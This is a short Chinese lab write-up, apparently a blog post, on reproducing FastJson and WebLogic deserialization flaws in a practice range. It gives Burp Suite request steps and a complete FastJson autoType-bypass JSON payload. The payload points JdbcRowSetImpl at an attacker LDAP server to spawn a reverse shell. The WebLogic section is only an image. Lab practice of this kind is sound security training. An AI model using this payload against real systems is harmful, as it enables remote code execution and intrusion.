---
title: "Java 反序列化：FastJson 与 WebLogic"
description: "在靶场复现 FastJson 与 WebLogic 反序列化漏洞的完整请求构造过程。"
pubDate: 2026-09-29
category: bachang-fupan
tags: ["FastJson", "WebLogic", "反序列化"]
draft: false
---

## FastJson

1.  bp拦截,发送到 Repeater
2. 修改请求方法和路径

在 Repeater 界面中：
- 将第一行的 `GET / HTTP/1.1` 修改为 `POST / HTTP/1.1
- 找到 `Host: 10.3.4.98:8090`，确认目标地址。

3. 添加请求头 (Header)

Fastjson 需要接收 JSON 格式的数据，所以必须声明 Content-Type。在 Header 部分（比如在 `User-Agent` 下面或最后一行）添加：
```
Content-Type: application/json
```

4. 在请求体（Body）中构造 Payload

在 Header 结束后，敲击回车空出一行，然后在下面粘贴Payload
```
{
  "a":{
    "@type":"java.lang.Class",
    "val":"com.sun.rowset.JdbcRowSetImpl"
  },
  "b":{
    "@type":"com.sun.rowset.JdbcRowSetImpl",
    "dataSourceName":"ldap://你的攻击机IP:1389/Basic/ReverseShell/你的攻击机IP/监听端口",
    "autoCommit":true
  }
}
```


![图 1](/images/java-fanxuliehua/img-01.webp)![图 2](/images/java-fanxuliehua/img-02.webp)

## Weblogic

![图 3](/images/java-fanxuliehua/img-03.webp)